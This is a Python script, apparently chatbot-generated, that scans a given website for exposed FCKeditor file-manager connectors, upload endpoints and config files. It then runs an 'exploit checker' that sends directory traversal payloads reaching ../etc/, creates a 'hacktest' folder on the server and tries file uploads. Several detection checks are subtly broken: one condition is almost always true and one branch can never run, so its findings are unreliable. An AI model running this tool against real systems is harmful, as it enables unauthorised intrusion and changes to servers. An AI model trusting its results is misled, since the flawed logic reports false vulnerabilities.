import requests
import sys
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed

# Disable SSL warnings for testing (optional)
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FCKeditorScanner:
    def __init__(self, target_url, timeout=10, threads=10):
        self.target_url = target_url.rstrip('/')
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.verify = False  # Ignore SSL cert errors
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Common FCKeditor vulnerable paths
        self.test_paths = [
            # File manager connectors
            "/fckeditor/editor/filemanager/browser/default/connectors/php/connector.php",
            "/fckeditor/editor/filemanager/browser/default/connectors/aspx/connector.aspx",
            "/fckeditor/editor/filemanager/browser/default/connectors/jsp/connector.jsp",
            "/fckeditor/editor/filemanager/browser/default/connectors/cfm/connector.cfm",
            "/fckeditor/editor/filemanager/upload/php/upload.php",
            "/fckeditor/editor/filemanager/upload/aspx/upload.aspx",
            "/fckeditor/editor/filemanager/upload/jsp/upload.jsp",
            "/fckeditor/editor/filemanager/upload/cfm/upload.cfm",
            
            # Alternative paths
            "/FCKeditor/editor/filemanager/browser/default/connectors/php/connector.php",
            "/fckeditor/editor/filemanager/connectors/php/connector.php",
            "/editor/filemanager/browser/default/connectors/php/connector.php",
            
            # ColdFusion specific
            "/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/connectors/cfm/upload.cfm",
            "/CFIDE/scripts/ajax/FCKeditor/editor/filemanager/browser/default/connectors/cfm/connector.cfm",
            
            # Configuration files (information disclosure)
            "/fckeditor/fckconfig.js",
            "/fckeditor/editor/fckeditor.html",
            "/fckeditor/editor/fckdialog.html",
            
            # Test for directory traversal
            "/fckeditor/editor/filemanager/browser/default/connectors/php/connector.php?Command=GetFoldersAndFiles&Type=Resource&CurrentFolder=../../../../",
        ]
    
    def check_path(self, path):
        """Check a single path for exposure"""
        url = urljoin(self.target_url, path)
        try:
            response = self.session.get(url, timeout=self.timeout)
            
            # Indicators of vulnerability/exposure
            is_vulnerable = False
            vuln_type = None
            
            if response.status_code == 200:
                content = response.text.lower()
                
                # Check for file manager exposure
                if 'connector' in path and ('command' in path or 'getfolders' in content):
                    if 'currentfolder' in content or 'folders' in content:
                        is_vulnerable = True
                        vuln_type = "FILE_MANAGER_EXPOSED"
                
                # Check for upload capability
                elif 'upload' in path and response.status_code == 200:
                    if 'error' not in content or 'invalid' not in content:
                        is_vulnerable = True
                        vuln_type = "UPLOAD_ENDPOINT"
                
                # Check for config exposure
                elif 'fckconfig.js' in path:
                    if 'config' in content:
                        is_vulnerable = True
                        vuln_type = "CONFIG_DISCLOSURE"
                
                # Check for directory traversal success
                elif '..' in path and response.status_code == 200:
                    if 'file' in content or 'folder' in content:
                        is_vulnerable = True
                        vuln_type = "DIR_TRAVERSAL"
                
                # Generic FCKeditor presence
                elif 'fckeditor' in content or 'fckconfig' in content:
                    is_vulnerable = True
                    vuln_type = "FCKEDITOR_PRESENT"
            
            return {
                'url': url,
                'status': response.status_code,
                'vulnerable': is_vulnerable,
                'type': vuln_type,
                'size': len(response.content)
            }
            
        except requests.exceptions.RequestException as e:
            return {
                'url': url,
                'status': 'ERROR',
                'vulnerable': False,
                'error': str(e)[:50]
            }
    
    def scan(self):
        """Run the full scan"""
        print(f"[*] Scanning target: {self.target_url}")
        print(f"[*] Testing {len(self.test_paths)} paths\n")
        
        results = []
        vulnerable_found = False
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            future_to_path = {executor.submit(self.check_path, path): path for path in self.test_paths}
            
            for future in as_completed(future_to_path):
                result = future.result()
                results.append(result)
                
                # Print results in real-time
                if result['vulnerable']:
                    vulnerable_found = True
                    print(f"[!] VULNERABLE: {result['url']}")
                    print(f"    └─ Type: {result['type']}")
                    print(f"    └─ Status: {result['status']}\n")
                elif result['status'] == 200:
                    print(f"[+] EXPOSED (non-vulnerable): {result['url']}")
                    print(f"    └─ Status: {result['status']}\n")
                elif result['status'] != 'ERROR' and result['status'] >= 400:
                    pass  # Silent for 404/403
                elif result['status'] == 'ERROR':
                    print(f"[-] ERROR: {result['url']} - {result.get('error', 'Unknown')}\n")
        
        # Summary
        print("\n" + "="*60)
        print("SCAN COMPLETE")
        print("="*60)
        
        vulnerable_paths = [r for r in results if r['vulnerable']]
        exposed_paths = [r for r in results if r['status'] == 200 and not r['vulnerable']]
        
        print(f"Total paths tested: {len(results)}")
        print(f"Vulnerable paths found: {len(vulnerable_paths)}")
        print(f"Non-vulnerable exposed paths: {len(exposed_paths)}")
        
        if vulnerable_found:
            print("\n[!] CRITICAL: Vulnerable FCKeditor endpoints detected!")
            print("[!] Immediate action required: Disable or upgrade immediately.")
        elif exposed_paths:
            print("\n[!] WARNING: FCKeditor components detected but not obviously vulnerable.")
            print("[!] Manual review recommended.")
        else:
            print("\n[+] No obvious FCKeditor exposure detected.")
        
        return results

## 🚀 Advanced Exploit Checker

class FCKeditorExploitChecker:
    def __init__(self, target_url):
        self.target_url = target_url.rstrip('/')
        self.session = requests.Session()
        self.session.verify = False
        
    def test_file_upload(self, upload_url):
        """Test if file upload is possible"""
        test_filename = "test_fckeditor.txt"
        test_content = "FCKeditor security test"
        
        files = {
            'NewFile': (test_filename, test_content, 'text/plain'),
        }
        
        # Common upload parameters
        params = {
            'Command': 'FileUpload',
            'Type': 'File',
            'CurrentFolder': '/'
        }
        
        try:
            response = self.session.post(upload_url, files=files, params=params, timeout=10)
            
            if response.status_code == 200:
                if 'error' not in response.text.lower() or '0' in response.text:
                    return {
                        'vulnerable': True,
                        'upload_url': upload_url,
                        'response': response.text[:200]
                    }
        except:
            pass
        
        return {'vulnerable': False}
    
    def test_directory_traversal(self, connector_url):
        """Test directory traversal vulnerability"""
        traversal_payloads = [
            "?Command=GetFoldersAndFiles&Type=Resource&CurrentFolder=../../../../",
            "?Command=GetFoldersAndFiles&Type=Resource&CurrentFolder=../../../../../../../../../../etc/",
            "?Command=CreateFolder&Type=Resource&CurrentFolder=../../../../&NewFolderName=hacktest"
        ]
        
        results = []
        for payload in traversal_payloads:
            url = connector_url + payload
            try:
                response = self.session.get(url, timeout=10)
                if response.status_code == 200:
                    if '../' in str(response.content) or 'etc' in str(response.content):
                        results.append({
                            'vulnerable': True,
                            'payload': payload,
                            'evidence': 'Directory listing or traversal successful'
                        })
            except:
                pass
        
        return results

## 📋 Main Execution

def main():
    if len(sys.argv) != 2:
        print("Usage: python fckeditor_scanner.py <target_url>")
        print("Example: python fckeditor_scanner.py https://example.com")
        sys.exit(1)
    
    target = sys.argv[1]
    
    # Run basic scanner
    scanner = FCKeditorScanner(target, timeout=10, threads=5)
    results = scanner.scan()
    
    # Optional: Run advanced checks on found vulnerable endpoints
    print("\n[*] Running advanced vulnerability checks...")
    exploit_checker = FCKeditorExploitChecker(target)
    
    for result in results:
        if result.get('vulnerable') and 'connector' in result['url']:
            print(f"\n[*] Testing {result['url']} for directory traversal...")
            trav_results = exploit_checker.test_directory_traversal(result['url'])
            if trav_results:
                print(f"[!] DIRECTORY TRAVERSAL VULNERABLE!")
                for tr in trav_results:
                    print(f"    └─ Payload: {tr['payload']}")
            
            print(f"\n[*] Testing for file upload...")
            # Try common upload URLs
            upload_url = result['url'].replace('connector.php', 'upload.php')
            upload_result = exploit_checker.test_file_upload(upload_url)
            if upload_result['vulnerable']:
                print(f"[!] FILE UPLOAD VULNERABLE at {upload_url}")

if __name__ == "__main__":
    main()
